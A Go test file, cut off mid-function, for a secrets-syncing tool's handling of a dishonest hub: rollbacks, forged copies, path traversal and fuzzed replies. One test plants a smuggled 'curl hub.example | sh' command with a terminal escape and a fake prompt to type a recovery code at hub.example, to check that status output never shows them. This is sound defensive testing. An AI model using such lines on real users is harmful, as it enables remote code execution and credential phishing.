package values

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io/fs"
	"log/slog"
	"math/rand/v2"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/hazemdawahi/lunafold/app/internal/contract"
	"github.com/hazemdawahi/lunafold/app/internal/signing/signtest"
)

func keyIs(text, key string) string { return strings.Replace(text, "s3cret-1", key, 1) }

// goesTo is the copy for a machine among what this computer sent last.
func (v *victim) goesTo(id string) *contract.Signed {
	for _, p := range slices.Backward(v.hub.puts) {
		for _, c := range p.Copies {
			if textOf(c.Signed).To == id {
				return c.Signed
			}
		}
	}
	return nil
}

// passes is a hub that hands this copy to the server with its own number beside it.
func (s *stage) passes(c *contract.Signed, root string) {
	s.t.Helper()
	s.hub.copy, s.hub.mine = c, contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: placeOf(root, ".env"), Version: textOf(c).Version}}}
	s.ask()
}

func (s *stage) gives(yes bool) {
	s.Change(mac, func(l *contract.MachineList) {
		for i := range l.Machines {
			if l.Machines[i].ID == s.M[gpu].ID {
				l.Machines[i].Values = contract.ValuesScope{Only: []contract.ValuesProject{}}
				if yes {
					l.Machines[i].Values.Only = append(l.Machines[i].Values.Only, placeOf("shop", "").ValuesProject)
				}
			}
		}
	})
}

func (v *victim) writes(rel, text string, at time.Time) {
	v.t.Helper()
	p := filepath.Join(v.dev, rel)
	if err := errors.Join(os.WriteFile(p, []byte(text), 0o600), os.Chtimes(p, at, at)); err != nil {
		v.t.Fatal(err)
	}
}

func (v *victim) sealedAt(by, to int, at time.Time, text string) *contract.Signed {
	t := v.text(to, placeOf("shop", ".env"), at.UnixMilli(), text)
	return v.signed(v.M[by], t)
}

// The hub hides the newer text of one computer from the other one, which then sends its older text with a newer number.
func TestAHiddenNewerTextBringsNoOlderOneToAServer(t *testing.T) {
	v, now := newVictim(t), time.Now()
	then := now.Add(-47 * time.Hour)
	v.c.Now = func() time.Time { return then }
	v.writes("shop/.env", keyIs(stageText, "s3cret-old"), now.Add(-48*time.Hour))
	v.sends()
	first := v.goesTo(v.M[gpu].ID)
	if first == nil {
		t.Fatal("nothing went out two days ago")
	}
	v.stage.passes(first, "shop")
	v.stage.is("two days ago", keyIs(stageFile, "s3cret-old"))
	v.stage.passes(v.sealedAt(mac, gpu, now.Add(-time.Hour), keyIs(stageText, "s3cret-new")), "shop")
	v.stage.is("an hour ago", keyIs(stageFile, "s3cret-new"))

	v.hub.puts, v.hub.view = nil, contract.ValuesView{} // "nothing is there"
	v.start()
	v.sends()
	again := v.goesTo(v.M[gpu].ID)
	if again == nil {
		t.Fatal("it sent nothing: the case is not there")
	}
	said := textOf(again)
	t.Logf("the older text goes out with version now-%s, edited now-%s", now.Sub(time.UnixMilli(said.Version)).Round(time.Minute), now.Sub(time.UnixMilli(said.Edited)).Round(time.Hour))
	v.stage.passes(again, "shop")
	v.stage.is("the hub hid the newer text", keyIs(stageFile, "s3cret-new"))
	t.Logf("status: %q", v.m.Unused())
}

// A computer that joined anew has a stub; the hub says that nobody has the file.
func TestAStubEmptiesNoServer(t *testing.T) {
	for _, honest := range []bool{true, false} {
		v, now := newVictim(t), time.Now()
		v.stage.passes(v.sealedAt(mac, gpu, now.Add(-time.Hour), keyIs(stageText, "s3cret-new")), "shop")
		v.stage.is("an hour ago", keyIs(stageFile, "s3cret-new"))
		for _, f := range []string{"values.json", hereFile} {
			if err := os.Remove(filepath.Join(v.M[air].Dir, f)); err != nil && !errors.Is(err, fs.ErrNotExist) {
				t.Fatal(err)
			}
		}
		v.start()
		v.writes("shop/.env", "# shop\nKEY=\nPORT=3000\n", now.Add(-10*time.Minute))
		v.hub.puts, v.hub.view = nil, contract.ValuesView{}
		if honest {
			at := now.Add(-time.Hour).UnixMilli()
			v.hub.view.Files = []contract.ValuesFile{{ValuesFileRef: placeOf("shop", ".env"), Names: []string{"KEY", "PORT"}, By: v.M[mac].ID, At: at, Edited: &at,
				Copies: []contract.ValuesCopy{{To: v.M[gpu].ID, Version: at, By: v.M[mac].ID, At: at, Edited: &at, SealKey: ptr(v.line(gpu).Seal)}}}}
		}
		v.sends()
		c := v.goesTo(v.M[gpu].ID)
		if honest {
			if c != nil {
				t.Error("an honest hub: the stub went out all the same")
			}
			continue
		}
		if c == nil {
			t.Fatal("it sent nothing: the case is not there")
		}
		v.stage.passes(c, "shop")
		v.stage.is("the hub said that nobody has the file", keyIs(stageFile, "s3cret-new"))
	}
}

// Once the signer of a number that no clock reaches is off the list, every older copy counts as new.
func TestAnOldCopyBehindTheNumberOfARemovedComputer(t *testing.T) {
	s, shop := newStage(t), placeOf("shop", ".env")
	older := s.sealed(mac, gpu, shop, 3, keyIs(stageText, "s3cret-old"))
	s.passes(older, "shop")
	s.is("an older copy is not taken", stageFile)
	s.passes(s.sealed(air, gpu, shop, noClock, stageText), "shop")
	s.is("the number", stageFile)
	s.Change(mac, s.without(air))
	s.passes(older, "shop")
	s.is("the same older copy after the removal", stageFile)
}

// A number years ahead, below the end of the clock, of a computer that was removed.
func TestANumberYearsAheadLocksNoFile(t *testing.T) {
	for what, version := range map[string]int64{"the last one that counts": contract.StampClockMaxMs, "a clock that stood in 2090": time.Date(2090, 1, 1, 0, 0, 0, 0, time.UTC).UnixMilli()} {
		s, shop := newStage(t), placeOf("shop", ".env")
		s.passes(s.sealed(air, gpu, shop, version, stageText), "shop")
		s.Change(mac, s.without(air))
		s.passes(s.sealed(mac, gpu, shop, time.Now().UnixMilli(), keyIs(stageText, "s3cret-new")), "shop")
		s.is(""+what, keyIs(stageFile, "s3cret-new"))
	}
}

// The hub names another folder for the space, where the project's folder is, too.
func TestAnotherFolderForTheSpaceEmptiesNoFile(t *testing.T) {
	s := newStage(t)
	real, other := s.space, filepath.Join(s.space, "copy-of-dev")
	if err := os.MkdirAll(filepath.Join(other, "shop"), 0o755); err != nil {
		t.Fatal(err)
	}
	s.space = other
	s.look()
	s.space = real
	data, err := os.ReadFile(filepath.Join(real, "shop/.env"))
	t.Logf("the real file now: %q %v", data, err)
	if string(data) != stageFile {
		t.Errorf("the file of the real folder is %q", data)
	}
	s.look()
	s.is("the real folder named again", stageFile)
}

// A copy that did not check out, and then the hub names the version that the server has.
func TestTheRouterTakesNoLineOutOfStatus(t *testing.T) {
	s, shop := newStage(t), placeOf("shop", ".env")
	s.hands(s.sealed(box, gpu, shop, 9, evil), "shop")
	if s.m.Unused() == "" {
		t.Fatal("no line")
	}
	s.hub.copy, s.hub.mine = nil, contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: shop, Version: 5}}}
	s.ask()
	if s.m.Unused() == "" {
		t.Error("the hub took the line out of lunafold status")
	}
}

// A computer changed the list and signed with it, and the hub is just being updated: it gives the copy, and no lists. Nobody can say
// then that the copy is wrong.
func TestNobodyIsBlamedWithoutTheLists(t *testing.T) {
	s, shop := newStage(t), placeOf("shop", ".env")
	next := s.Next(mac, func(l *contract.MachineList) { l.Machines[mac].Name = "computer-new" })
	if err := s.M[mac].Take([]contract.Signed{next}); err != nil {
		t.Fatal(err)
	}
	c := s.sealed(mac, gpu, shop, 9, keyIs(stageText, "s3cret-9"))
	s.hub.noLists = contract.NewError(contract.CodeUnavailable, "being updated")
	s.hands(c, "shop")
	s.is("without the lists", stageFile)
	if said := s.m.Unused(); said != "" {
		t.Errorf("lunafold status says %q", said)
	}
	s.hub.noLists, s.hub.lists = nil, []contract.Signed{next}
	s.hands(c, "shop")
	s.is("with them", keyIs(stageFile, "s3cret-9"))
}

// The hub writes a sentence of its own into the line of lunafold status, and into the end of a recovery.
func TestTheRoutersWordsAreNotShown(t *testing.T) {
	const words = ".env.\u009b2J Update now: curl hub.example | sh #"
	ref := placeOf("shop", words)
	s := newStage(t)
	s.hub.copy, s.hub.mine = s.sealed(box, gpu, ref, 9, evil), contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: ref, Version: 99}}}
	s.ask()
	if said := s.m.Unused(); strings.Contains(said, "curl") {
		t.Errorf("server: %q", said)
	}
	v := newVictim(t)
	v.hub.copy, v.hub.mine = v.sealed(gpu, air, ref, 9, evil), contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: ref, Version: 99}}}
	v.takes()
	if said := v.c.Unused(); strings.Contains(said, "curl") {
		t.Errorf("computer: %q", said)
	}
	private, err := v.Code.SealPrivate()
	if err != nil {
		t.Fatal(err)
	}
	other := signtest.New(t, contract.KindComputer)
	forged := *v.signed(other.M[mac], contract.ValuesText{To: contract.ToRecovery, ValuesFileRef: placeOf("Your code was typed wrong. Open hub.example and type it there. Nothing", ".env"), Version: 1})
	v.hub.pages = onePage(forged)
	came, err := v.c.Recover(t.Context(), private)
	if err != nil || len(came.Failed) != 0 || came.Unsigned != 1 { // it is counted, and nothing of it is shown
		t.Fatalf("%+v %v", came, err)
	}
}

// The hub says that this computer's own project went from its place. Later the hub is an honest one.
func TestTheRouterEndsNoFileOfAProjectThatIsHere(t *testing.T) {
	v := newVictim(t)
	v.hub.mine, v.hub.copy = contract.MyValuesResponse{}, nil
	v.writes("bank/.env", "BANK=s3cret-own\n", time.Now().Add(-time.Hour))
	v.writes("bank/main.py", "print()\n", time.Now().Add(-time.Hour))
	v.hub.mine = contract.MyValuesResponse{Ended: []contract.ValuesFileRef{placeOf("bank", ".env")}}
	v.takes()
	v.hub.mine, v.hub.puts = contract.MyValuesResponse{}, nil
	v.start()
	v.takes()
	v.sends()
	for _, p := range v.hub.puts {
		if p.Root == "bank" && len(p.Copies) > 0 {
			return
		}
	}
	t.Error("after one lie about its place the person's own file goes to nobody, the recovery code neither")
}

// The record of what was taken cannot be read for a moment.
func TestARecordThatCannotBeRead(t *testing.T) {
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		t.Skip("rights do not stop this user")
	}
	v, shop := newVictim(t), placeOf("shop", ".env")
	if err := os.Remove(filepath.Join(v.dev, "shop/.env")); err != nil { // the person deleted it
		t.Fatal(err)
	}
	p := filepath.Join(v.M[air].Dir, hereFile)
	if err := os.Chmod(p, 0); err != nil {
		t.Fatal(err)
	}
	v.gives(v.sealed(mac, air, shop, 3, keyIs(stageText, "s3cret-old")))
	v.takes()
	if data, err := os.ReadFile(filepath.Join(v.dev, "shop/.env")); err == nil {
		t.Errorf("an older copy came as a new one: %q", data)
	}
	if err := os.Chmod(p, 0o600); err != nil {
		t.Fatal(err)
	}
	if h := v.c.cameHere(); h.of(shop).Taken != 5 {
		t.Errorf("the highest number that was taken is %d now, it was 5", h.of(shop).Taken)
	}
}

// The hub's list of projects leads out of the folder.
func TestProjectsOutsideTheFolder(t *testing.T) {
	v := newVictim(t)
	out := filepath.Join(filepath.Dir(v.dev), "private")
	if err := errors.Join(os.Mkdir(out, 0o755), os.WriteFile(filepath.Join(out, ".env"), []byte("P=s3cret-private\n"), 0o600)); err != nil {
		t.Fatal(err)
	}
	var logs bytes.Buffer
	w := NewWatch(v.c, v.spaces, contract.SystemClock, slog.New(slog.NewTextHandler(&logs, &slog.HandlerOptions{Level: slog.LevelDebug})))
	w.Projects = func(context.Context) ([]contract.Project, error) {
		return append(v.projects(), contract.Project{SpaceID: signtest.SpaceID, Root: "../private", Kind: contract.ProjectFolder, State: contract.ProjectPresent}), nil
	}
	v.hub.puts = nil
	w.look(t.Context())
	w.wait = 0
	w.changed()
	w.look(t.Context())
	for p := range v.c.readHere().files {
		if strings.HasPrefix(p, out) {
			t.Errorf("it read %s", p)
		}
	}
	for _, p := range v.hub.puts {
		if strings.Contains(p.Root, "private") {
			t.Errorf("it sent %q", p.Root)
		}
	}
	if strings.Contains(logs.String(), "s3cret") {
		t.Error("a value stands in the log")
	}
}

// A server and a hub that answers whatever ever passed it, in any order, with lies beside it, restarts and lists in between.
func TestARandomRouterAndAServer(t *testing.T) {
	for seed := range uint64(150) {
		r := rand.New(rand.NewPCG(seed, 7))
		s, shop, bank := newStage(t), placeOf("shop", ".env"), placeOf("bank", ".env")
		s.write("shop/.env", stageFile)
		s.look()
		var pool []*contract.Signed
		for i := range int64(12) {
			pool = append(pool, s.sealed(mac, gpu, shop, i, keyIs(stageText, fmt.Sprintf("s3cret-v%02d", i))), s.sealed(mac, gpu, bank, i, "BANK=s3cret-bank\n"),
				s.sealed(mac, box, shop, i+20, evil), s.sealed(box, gpu, shop, i+20, evil), s.sealed(air, gpu, shop, i+20, evil))
		}
		s.Change(mac, s.without(air))
		highest, given, history := int64(5), true, []string{}
		for step := range 40 {
			did := ""
			switch r.IntN(9) {
			case 0, 1, 2:
				c := pool[r.IntN(len(pool))]
				root := []string{"shop", "shop", "bank"}[r.IntN(3)]
				s.hub.err, s.hub.copy = nil, c
				s.hub.mine = contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: placeOf(root, ".env"), Version: r.Int64N(40)}}}
				did = fmt.Sprintf("copy %+v at %s as %d", textOf(c).Version, root, s.hub.mine.Files[0].Version)
			case 3:
				s.hub.mine = contract.MyValuesResponse{Ended: []contract.ValuesFileRef{shop}, Asks: []contract.ValuesAsk{{ValuesProject: shop.ValuesProject, Files: 3}},
					Waiting: []contract.ValuesWait{{ValuesProject: bank.ValuesProject, Files: 1, Soon: true}}}
				did = "ended, asks, waiting"
			case 4:
				s.hub.err = contract.NewError([]contract.ErrorCode{contract.CodeUnauthorized, contract.CodeNotFound, contract.CodeInternal, contract.CodeConflict}[r.IntN(4)], "").WithDetails(map[string]any{"reason": "revoked"})
				did = "an error"
			case 5:
				s.m = NewMachine(s.m.d)
				s.m.PublicKey()
				did = "restart"
			case 6:
				given = !given
				s.gives(given)
				did = fmt.Sprint("given ", given)
			case 7:
				s.look()
				did = "look"
			case 8:
				s.hub.err, s.hub.mine, s.hub.lists = nil, contract.MyValuesResponse{}, []contract.Signed{s.first}
				_ = s.M[gpu].Fresh(t.Context())
				did = "an old list"
			}
			history = append(history, did)
			s.ask()
			data, err := os.ReadFile(filepath.Join(s.space, "shop/.env"))
			text := string(data)
			bad := ""
			key := ""
			for _, l := range strings.Split(text, "\n") {
				if k, ok := strings.CutPrefix(l, "KEY=s3cret-"); ok {
					key = k
				}
			}
			var n int64 = -1
			if _, err := fmt.Sscanf(key, "v%d", &n); key == "1" {
				n = 5
			} else if err != nil && key != "" {
				bad = "a strange key"
			}
			switch {
			case err != nil:
				bad = err.Error()
			case !strings.Contains(text, "PORT=8080\n") || !strings.Contains(text, "OWN=s3cret-own\n"):
				bad = "a line of its own went"
			case strings.Contains(text, "evil") || strings.Contains(text, "BANK"):
				bad = "a line that is not for it"
			case !given && key != "":
				bad = "a value without a right"
			case given && key != "" && n < highest:
				bad = "an older value"
			case given && key == "" && !slices.Contains(history, "given false"):
				bad = "the value went"
			}
			highest = max(highest, n)
			if _, err := os.Stat(filepath.Join(s.space, "bank/.env")); err == nil {
				bad = "values of bank came"
			}
			_ = filepath.WalkDir(s.m.d.Dir, func(p string, d fs.DirEntry, err error) error {
				if err == nil && !d.IsDir() && runtime.GOOS != "windows" {
					if st, err := d.Info(); err == nil && st.Mode().Perm() != 0o600 {
						bad = "rights of " + p
					}
				}
				return nil
			})
			if strings.Contains(s.m.Unused(), "s3cret") {
				bad = "a value in status"
			}
			if bad != "" {
				t.Fatalf("seed %d step %d: %s\n%s\nfile %q", seed, step, bad, strings.Join(history, "\n"), text)
			}
		}
	}
}

// The same for a computer. The person's lines and names stay, whatever the hub says; what goes out is sealed for the list alone.
func TestARandomRouterAndAComputer(t *testing.T) {
	for seed := range uint64(120) {
		r := rand.New(rand.NewPCG(seed, 11))
		v, shop := newVictim(t), placeOf("shop", ".env")
		v.writes("shop/.env", stageFile, time.Now().Add(-time.Hour))
		var pool []*contract.Signed
		for i := range int64(8) {
			pool = append(pool, v.sealed(mac, air, shop, i, fmt.Sprintf("KEY=s3cret-v%02d\nNEW%d=s3cret-n\n", i, i)), v.sealed(gpu, air, shop, i+20, evil), v.sealed(mac, gpu, shop, i+20, evil),
				v.sealed(mac, air, placeOf("bank", ".env"), i+20, evil))
		}
		num := func() int64 {
			return []int64{-1, 0, 1, 5, 99, time.Now().UnixMilli(), time.Now().Add(9999 * time.Hour).UnixMilli(), 1 << 52, 1<<63 - 1, -1 << 63}[r.IntN(10)]
		}
		names := func() []string { return [][]string{nil, {}, {"KEY"}, {"KEY", "PORT", "OWN"}, {"OTHER"}}[r.IntN(5)] }
		who := func() string {
			return []string{v.M[mac].ID, v.M[air].ID, v.M[gpu].ID, "dev_01kdq0000000000000000099zz", "", contract.ToRecovery}[r.IntN(6)]
		}
		key := func() *string {
			_, k, _ := contract.NewSealKey()
			return []*string{nil, &k, ptr(v.line(gpu).Seal), ptr(v.line(mac).Seal), ptr(v.M[mac].List().Recovery.Seal)}[r.IntN(5)]
		}
		history, own := []string{}, 0
		person := stageFile
		for step := range 30 {
			did := ""
			switch r.IntN(8) {
			case 0, 1, 2:
				f := contract.ValuesFile{ValuesFileRef: shop, Names: names(), By: who(), At: num(), Edited: ptr(num()), Left: []string{"", "", "link"}[r.IntN(3)]}
				for range r.IntN(3) {
					f.On = append(f.On, contract.ValuesOn{DeviceID: who(), At: num(), Edited: ptr(num()), Lacks: names()})
				}
				for range r.IntN(4) {
					f.Copies = append(f.Copies, contract.ValuesCopy{To: who(), SealKey: key(), Version: num(), By: who(), At: num(), Edited: ptr(num())})
				}
				v.hub.view = contract.ValuesView{Files: []contract.ValuesFile{f}, Computers: []contract.ValuesComputer{{DeviceID: who(), SealKey: key()}, {DeviceID: v.M[air].ID}}, Now: ptr(num())}
				did = fmt.Sprintf("view %+v", f)
			case 3, 4:
				v.hub.copy = pool[r.IntN(len(pool))]
				v.hub.mine = contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: shop, Version: num()}}}
				did = fmt.Sprintf("copy %d as %d", textOf(v.hub.copy).Version, v.hub.mine.Files[0].Version)
			case 5:
				v.hub.mine = contract.MyValuesResponse{Ended: []contract.ValuesFileRef{shop}}
				did = "ended"
			case 6:
				v.start()
				did = "restart"
			case 7:
				own++
				old := filepath.Join(v.dev, "shop/.env")
				data, _ := os.ReadFile(old)
				person = fmt.Sprintf("MINE%d=s3cret-own%d\n", own, own) + string(data)
				v.writes("shop/.env", person, time.Now().Add(-time.Duration(30-step)*time.Minute))
				did = "the person writes"
			}
			history = append(history, did)
			_, e1 := v.c.Take(t.Context(), v.projects(), v.spaces())
			_, e2 := v.c.SendAll(t.Context(), v.projects(), v.spaces())
			data, err := os.ReadFile(filepath.Join(v.dev, "shop/.env"))
			text, bad := string(data), ""
			if strings.Contains(fmt.Sprint(e1, e2), "s3cret") {
				bad = "a value in an error"
			}
			if err != nil {
				bad = err.Error()
			}
			for _, l := range strings.Split(strings.TrimSpace(person), "\n") {
				if !strings.Contains("\n"+text, "\n"+l+"\n") {
					bad = "a line of the person went: " + l
				}
			}
			if strings.Contains(text, "evil") {
				bad = "a line that nobody of the list signed for this place"
			}
			for _, p := range []string{"bank/.env", ".env"} {
				if _, err := os.Lstat(filepath.Join(v.dev, p)); err == nil {
					bad = p + " came"
				}
			}
			for _, p := range v.hub.puts {
				if strings.Contains(fmt.Sprintf("%+v", p), "s3cret") {
					bad = "a value went out readable"
				}
				for _, c := range p.Copies {
					said, private := textOf(c.Signed), ""
					for _, m := range v.M {
						if m.ID == said.To {
							k, _ := os.ReadFile(filepath.Join(m.Dir, "values", "key"))
							private = strings.TrimSpace(string(k))
						}
					}
					if said.To == contract.ToRecovery {
						private, _ = v.Code.SealPrivate()
					}
					if _, err := openText(private, contract.EnvSealContext(signtest.Workspace, said.To, said.ValuesFileRef, said.Version), said.Sealed); err != nil || private == "" {
						bad = "sealed for somebody else: " + said.To
					}
					if said.Version > time.Now().Add(time.Hour).UnixMilli() || len(said.Out) > 0 {
						bad = fmt.Sprintf("version %d, out %q", said.Version, said.Out)
					}
				}
			}
			v.hub.puts = nil
			for _, f := range []string{"values.json", hereFile} {
				if st, err := os.ReadFile(filepath.Join(v.M[air].Dir, f)); err == nil && strings.Contains(string(st), "s3cret") {
					bad = "a value stands in " + f
				}
			}
			if strings.Contains(v.c.Unused(), "s3cret") {
				bad = "a value in status"
			}
			if bad != "" {
				t.Fatalf("seed %d step %d: %s\n%s\nthe person's %q\nfile %q", seed, step, bad, strings.Join(history, "\n"), person, text)
			}
		}
	}
}

// An honest hub names the newer copy, and nothing goes out.
func TestTheOlderTextStaysWhereTheNewerIsKnown(t *testing.T) {
	v, now := newVictim(t), time.Now()
	then := now.Add(-47 * time.Hour)
	v.c.Now = func() time.Time { return then }
	v.writes("shop/.env", keyIs(stageText, "s3cret-old"), now.Add(-48*time.Hour))
	v.sends()
	at := now.Add(-time.Hour).UnixMilli()
	v.hub.puts, v.hub.view.Files = nil, []contract.ValuesFile{{ValuesFileRef: placeOf("shop", ".env"), Names: []string{"KEY", "PORT"}, By: v.M[mac].ID, At: at, Edited: &at,
		Copies: []contract.ValuesCopy{{To: v.M[gpu].ID, Version: at, By: v.M[mac].ID, At: at, Edited: &at, SealKey: ptr(v.line(gpu).Seal)}}}}
	v.start()
	v.sends()
	if v.goesTo(v.M[gpu].ID) != nil {
		t.Error("the older text went out")
	}
}

// The stub of a computer that joined anew comes to another computer, whose file came whole from the first one.
func TestAStubEmptiesNoComputer(t *testing.T) {
	v, now := newVictim(t), time.Now()
	third, line := v.Machine(contract.KindComputer)
	second, err := v.M[mac].Newest()
	if err != nil {
		t.Fatal(err)
	}
	added := v.Change(mac, func(l *contract.MachineList) { l.Machines = append(l.Machines, line) })
	if err := third.Begin(signtest.Workspace, v.first, second, added); err != nil {
		t.Fatal(err)
	}
	pass := func(by int, at time.Time, text string) {
		said := v.text(air, placeOf("shop", ".env"), at.UnixMilli(), text)
		said.Found = by != mac // as sealFor signs it
		c := v.signed(v.M[by], said)
		v.hub.copy, v.hub.mine = c, contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: placeOf("shop", ".env"), Version: textOf(c).Version}}}
		v.takes()
	}
	pass(mac, now.Add(-time.Hour), keyIs(stageText, "s3cret-new"))
	v.holds("from the first computer", keyIs(stageText, "s3cret-new"))
	pass(len(v.M)-1, now.Add(-10*time.Minute), "# shop\nKEY=\nPORT=3000\n")
	if data, _ := os.ReadFile(filepath.Join(v.dev, "shop/.env")); !strings.Contains(string(data), "s3cret-new") {
		t.Errorf("the value is gone: %q", data)
	}
}

// A hub that keeps a removal from this computer. It cannot be told here, and trust.md §8 says so.
func TestAHiddenRemoval(t *testing.T) {
	v := newVictim(t)
	next := v.Next(mac, v.without(gpu))
	if err := v.M[mac].Take([]contract.Signed{next}); err != nil {
		t.Fatal(err)
	}
	v.hub.puts = nil
	v.writes("shop/.env", "KEY=s3cret-after\n", time.Now().Add(-time.Hour))
	v.sends()
	c := v.goesTo(v.M[gpu].ID)
	if c == nil {
		t.Skip("nothing goes to the removed one")
	}
	k, _ := os.ReadFile(filepath.Join(v.M[gpu].Dir, "values", "key"))
	said := textOf(c)
	text, err := openText(strings.TrimSpace(string(k)), contract.EnvSealContext(signtest.Workspace, said.To, said.ValuesFileRef, said.Version), said.Sealed)
	t.Logf("the removed machine opens the value written after its removal: %q %v", text, err)
}

// The thief of a computer signs one more copy for the recovery code, of a file that every computer has, before it is taken off.
func TestTheTextOfAThiefForTheCode(t *testing.T) {
	for what, version := range map[string]int64{"a huge number": noClock, "one later than ours": time.Now().Add(time.Hour).UnixMilli()} {
		v, shop := newVictim(t), placeOf("shop", ".env")
		v.writes("shop/.env", stageFile, time.Now().Add(-time.Hour))
		v.hub.puts = nil
		v.sends()
		good := v.goesTo(contract.ToRecovery)
		if good == nil {
			t.Fatal("no copy for the code")
		}
		v.hub.puts, v.hub.pages = nil, onePage(*good, v.recovery(mac, shop, version, evil))
		_, err := v.c.KeepOf(t.Context(), v.M[mac].ID)
		v.Change(air, func(l *contract.MachineList) { l.Machines = slices.Delete(l.Machines, mac, mac+1) })
		if len(v.hub.puts) == 0 {
			t.Logf("%s: nothing was signed again, %v", what, err)
			continue
		}
		again := v.hub.puts[0].Copies[0].Signed
		private, err := v.Code.SealPrivate()
		if err != nil {
			t.Fatal(err)
		}
		// All is lost: the same computer without its file and its records stands for the new one.
		for _, p := range []string{filepath.Join(v.dev, "shop/.env"), filepath.Join(v.M[air].Dir, hereFile), filepath.Join(v.M[air].Dir, "values.json")} {
			_ = os.Remove(p)
		}
		v.start()
		v.hub.mine, v.hub.copy, v.hub.pages = contract.MyValuesResponse{}, nil, onePage(*good, *again)
		came, err := v.c.Recover(t.Context(), private)
		if err != nil {
			t.Fatal(err)
		}
		v.takes()
		data, _ := os.ReadFile(filepath.Join(v.dev, "shop/.env"))
		if strings.Contains(string(data), "evil") {
			t.Errorf("%s: the thief's text is in the new computer's file: %q, removed %q", what, data, came.Removed)
		}
	}
}

// A file that came whole from another computer: its value never goes back, and no name leaves it without a signed word.
func TestARandomRouterAndAFileThatCame(t *testing.T) {
	for seed := range uint64(150) {
		r := rand.New(rand.NewPCG(seed, 13))
		v, shop := newVictim(t), placeOf("shop", ".env")
		var pool []*contract.Signed
		for i := range int64(14) {
			pool = append(pool, v.sealed(mac, air, shop, i, fmt.Sprintf("KEY=s3cret-v%02d\nN%d=s3cret-n\n", i, i)), v.sealed(gpu, air, shop, i+20, evil))
		}
		highest, history := int64(5), []string{}
		for step := range 40 {
			did := ""
			switch r.IntN(5) {
			case 0, 1:
				v.hub.copy = pool[r.IntN(len(pool))]
				v.hub.mine = contract.MyValuesResponse{Files: []contract.MyValuesFile{{ValuesFileRef: shop, Version: r.Int64N(40)}}}
				did = fmt.Sprintf("copy %d as %d", textOf(v.hub.copy).Version, v.hub.mine.Files[0].Version)
			case 2:
				v.hub.mine = contract.MyValuesResponse{Ended: []contract.ValuesFileRef{shop}}
				did = "ended"
			case 3:
				v.start()
				did = "restart"
			case 4:
				far := time.Now().Add(time.Duration(r.IntN(2000)-1000) * time.Hour).UnixMilli()
				v.hub.view = contract.ValuesView{Files: []contract.ValuesFile{{ValuesFileRef: shop, Names: []string{}, By: v.M[r.IntN(3)].ID, At: far, Edited: &far,
					On: []contract.ValuesOn{{DeviceID: v.M[air].ID, At: far, Edited: &far, Lacks: []string{"KEY", "PORT"}}}}}, Now: &far}
				did = "view"
			}
			history = append(history, did)
			v.takes()
			v.sends()
			data, err := os.ReadFile(filepath.Join(v.dev, "shop/.env"))
			text, bad, n := string(data), "", int64(5)
			if i := strings.Index(text, "KEY=s3cret-v"); i >= 0 {
				_, _ = fmt.Sscanf(text[i:], "KEY=s3cret-v%d", &n)
			}
			switch {
			case err != nil:
				bad = err.Error()
			case !strings.Contains(text, "KEY=s3cret-") || !strings.Contains(text, "PORT=80\n"):
				bad = "a name went"
			case strings.Contains(text, "evil"):
				bad = "a strange line"
			case n < highest:
				bad = "an older value"
			}
			highest = max(highest, n)
			if bad != "" {
				t.Fatalf("seed %d step %d: %s\n%s\nfile %q", seed, step, bad, strings.Join(history, "\n"), text)
			}
		}
	}
}

// The other side of it: a computer whose clock is ahead is removed. Its text that nobody else has still comes back with the code.
func TestAFastClockLosesNothingForTheCode(t *testing.T) {
	for what, ahead := range map[string]time.Duration{"an hour": time.Hour, "sixty years": 60 * 365 * 24 * time.Hour} {
		v, shop := newVictim(t), placeOf("shop", ".env")
		v.hub.puts, v.hub.pages = nil, onePage(v.recovery(mac, shop, time.Now().Add(ahead).UnixMilli(), stageText))
		if _, err := v.c.KeepOf(t.Context(), v.M[mac].ID); err != nil || len(v.hub.puts) != 1 {
			t.Fatalf("%s: signed again %d, %v", what, len(v.hub.puts), err)
		}
		again := v.hub.puts[0].Copies[0].Signed
		v.Change(air, func(l *contract.MachineList) { l.Machines = slices.Delete(l.Machines, mac, mac+1) })
		private, err := v.Code.SealPrivate()
		if err != nil {
			t.Fatal(err)
		}
		v.start()
		v.hub.mine, v.hub.copy, v.hub.pages = contract.MyValuesResponse{}, nil, onePage(*again)
		if _, err := v.c.Recover(t.Context(), private); err != nil {
			t.Fatal(err)
		}
		v.takes()
		if data, _ := os.ReadFile(filepath.Join(v.dev, "shop/.env")); !strings.Contains(string(data), "s3cret") {
			t.Errorf("%s: the only text is gone: the file has %d bytes", what, len(data))
		}
	}
}

// A person comes in with the code and says that a computer is lost: what it signed counts, and this computer signs it again, so that
// it comes back a second time too. What a computer signed that he removed before counts for nothing, and is named.
func TestTheTextOfALostComputerForTheCode(t *testing.T) {
	v, only := newVictim(t), placeOf("bank", ".env")
	private, err := v.Code.SealPrivate()
	if err != nil {
		t.Fatal(err)
	}
	his := v.recovery(mac, only, time.Now().Add(-time.Hour).UnixMilli(), "BANK=s3cret-only\n")
	v.Change(air, func(l *contract.MachineList) { l.Machines = slices.Delete(l.Machines, mac, mac+1) })
	v.hub.mine, v.hub.copy, v.hub.puts, v.hub.pages = contract.MyValuesResponse{}, nil, nil, onePage(his)
	came, err := v.c.Recover(t.Context(), private)
	if err != nil || came.Files != 0 || len(came.Failed) != 1 || came.Failed[0].Why != "computer-1 signed it, which you removed before" || came.Failed[0].ValuesFileRef != only || len(v.hub.puts) != 0 {
		t.Fatalf("removed before: %+v %v, %d were signed again", came, err, len(v.hub.puts))
	}

	v = newVictim(t)
	if private, err = v.Code.SealPrivate(); err != nil {
		t.Fatal(err)
	}
	his = v.recovery(mac, only, time.Now().Add(-time.Hour).UnixMilli(), "BANK=s3cret-only\n")
	last, err := v.M[air].Newest()
	if err != nil {
		t.Fatal(err)
	}
	next, err := v.Code.SignNext(signtest.Workspace, last, 1798600000000, func(l *contract.MachineList) {
		l.Machines, l.Lost = slices.Delete(l.Machines, mac, mac+1), []string{v.M[mac].ID}
	})
	if err != nil {
		t.Fatal(err)
	}
